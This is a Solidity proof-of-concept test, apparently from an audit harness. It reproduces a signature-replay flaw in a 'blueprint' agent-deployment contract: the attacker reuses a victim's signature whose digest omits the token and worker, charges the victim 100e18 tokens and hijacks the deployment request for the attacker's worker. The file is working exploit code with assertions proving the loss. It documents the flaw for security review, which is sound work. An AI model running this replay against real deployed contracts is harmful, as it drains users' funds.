// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);
        address worker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Protocol setup: enable mockToken as payment token with a real cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim signs a deployment digest. The digest binds only
        // (projectId, base64Proposal, serverURL) -- NOT tokenAddress or worker.
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the victim's signature, substituting a costly token
        // and their own worker. The victim is charged CREATE_AGENT_OP.
        vm.prank(attacker);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, proposal, worker, url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertLt(afterBal, beforeBal, "victim did not lose funds");
        assertEq(beforeBal - afterBal, 100e18, "unexpected fee amount");

        // The replayed request is recorded against the victim's address and
        // the attacker's worker, hijacking the deployment slot.
        assertEq(blueprint.getLatestDeploymentRequestID(victim), requestID, "request not attributed to victim");
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 1, "deployment list not populated");
        assertEq(ids[0], requestID, "hijacked requestID missing");

        // Attacker's worker can claim the victim's paid deployment request.
        vm.prank(worker);
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "attacker worker could not claim paid request");
    }
}

